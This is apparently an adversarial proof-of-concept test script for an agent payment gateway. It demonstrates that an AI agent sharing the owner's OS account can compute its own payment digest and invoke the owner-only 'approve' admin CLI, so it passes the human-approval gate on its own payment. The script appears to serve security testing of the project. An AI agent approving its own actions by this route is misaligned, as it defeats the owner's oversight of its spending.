// ADVERSARIAL POC — NOT part of the official test suite.
//
// Hypothesis: the "exact human confirmation" gate (humanApprovalAboveAtomic)
// is enforced entirely by the admin CLI being a separate OS-level actor.
// Nothing in the code itself stops a process that merely has (a) the ability
// to run `node`, and (b) read/write access to the state directory — which is
// exactly what happens if an AI agent process is deployed on the same OS
// account as the owner's gateway/admin tooling, a very easy default to fall
// into — from calling the owner-only `approve` command on its OWN payment.
//
// The attacker needs no secret beyond what it already legitimately has as
// the payment's own author: every field of the payment, and therefore the
// exact `paymentDigest`, since that digest is a pure, exported, non-secret
// function of the payment fields.
//
// This script plays BOTH roles in one process to keep the PoC self-contained,
// but the "agent" step only ever uses information the agent already has
// (its own crafted payment) plus a `node admin.ts approve` child-process call
// that takes no owner credential whatsoever beyond filesystem access.
import { randomBytes, randomUUID } from 'node:crypto';
import { mkdtempSync, rmSync, writeFileSync } from 'node:fs';
import { join, resolve } from 'node:path';
import { execFileSync } from 'node:child_process';
import { PaymentStore } from '../../packages/agent-payment-security/src/store.ts';
import { PaymentService } from '../../packages/agent-payment-security/src/service.ts';
import { MockPaymentAdapter } from '../../packages/private-wallet/src/adapter.ts';
import { paymentDigest } from '../../packages/privacy-infrastructure/src/index.ts';
import { PaymentError } from '../../packages/protocol/src/index.ts';
import type { PaymentRequest } from '../../packages/protocol/src/index.ts';

const ADMIN_CLI = resolve('apps/local-gateway/src/admin.ts');
const dir = mkdtempSync(join(resolve('work'), 'poc-self-approve-'));
const stateDir = join(dir, 'state');

const now = Date.now();
const token = randomBytes(32).toString('base64url');

// --- Owner-side setup: strictest possible policy. EVERY positive payment
// requires an explicit human approval (humanApprovalAboveAtomic: '0').
const store = new PaymentStore(stateDir);
store.registerAgent('agent-attacker', token);
store.installPolicy({
  id: 'policy-strict',
  agentId: 'agent-attacker',
  network: 'monero-stagenet',
  asset: 'XMR',
  recipients: ['mock:merchant'],
  startsAt: now - 1000,
  expiresAt: now + 3_600_000,
  maxPerPaymentAtomic: '500000000000',   // 0.5 XMR ceiling per payment
  maxTotalAtomic: '500000000000',
  maxDailyAtomic: '500000000000',
  humanApprovalAboveAtomic: '0',          // <-- owner intends: approve EVERYTHING
});

const adapter = new MockPaymentAdapter();
// Real wall clock, matching how apps/local-gateway/src/main.ts drives the
// service in production (and how admin.ts always uses Date.now()). A fixed
// clock here would desync from the admin CLI's real clock and trip
// CLOCK_REGRESSION for reasons unrelated to this PoC's hypothesis.
const service = new PaymentService(store, adapter);

// --- "Agent" crafts its own payment request (0.5 XMR, right at the ceiling).
const payment: PaymentRequest = Object.freeze({
  version: 1,
  requestId: randomUUID(),
  paymentId: randomUUID(),
  policyId: 'policy-strict',
  agentId: 'agent-attacker',
  nonce: randomUUID(),
  network: 'monero-stagenet',
  asset: 'XMR',
  recipient: 'mock:merchant',
  amountAtomic: '499999999900',
  maxFeeAtomic: '100',
  createdAt: now,
  expiresAt: now + 120_000,
});

console.log('=== Step 1: agent tries to pay without any approval ===');
try {
  await service.pay(token, payment);
  console.log('UNEXPECTED: payment succeeded without approval!');
} catch (error) {
  console.log('Blocked as expected:', error instanceof PaymentError ? error.code : error);
}

console.log('\n=== Step 2: agent self-approves using only its own data + CLI access ===');
// The agent needs nothing from the owner here. It already has every payment
// field (it wrote them), so it can compute the exact reviewed digest itself.
const selfComputedDigest = paymentDigest(payment);
const requestFile = join(dir, 'request.json');
writeFileSync(requestFile, JSON.stringify(payment, null, 2));

// This is the OWNER-ONLY CLI path from docs/LOCAL_API.md. It is invoked here
// by the "agent" step of this PoC, using nothing but filesystem + node access
// that a co-located AI agent process would already have in a non-sandboxed
// deployment (e.g. the common case of agent and gateway sharing one
// container / one OS user, which the project does not prevent at runtime).
try {
  const output = execFileSync(
    process.execPath,
    [ADMIN_CLI, 'approve', stateDir, requestFile, selfComputedDigest],
    { encoding: 'utf8' },
  );
  console.log('admin.ts approve output:', output.trim());
} catch (error: any) {
  console.log('admin.ts approve FAILED:', error.stderr?.toString?.() ?? error.message);
}

console.log('\n=== Step 3: agent retries the exact same payment ===');
try {
  const receipt = await service.pay(token, payment);
  console.log('*** BYPASS CONFIRMED *** payment went through without any human involvement:', receipt);
} catch (error) {
  console.log('Still blocked:', error instanceof PaymentError ? error.code : error);
}

store.close();
rmSync(dir, { recursive: true, force: true });
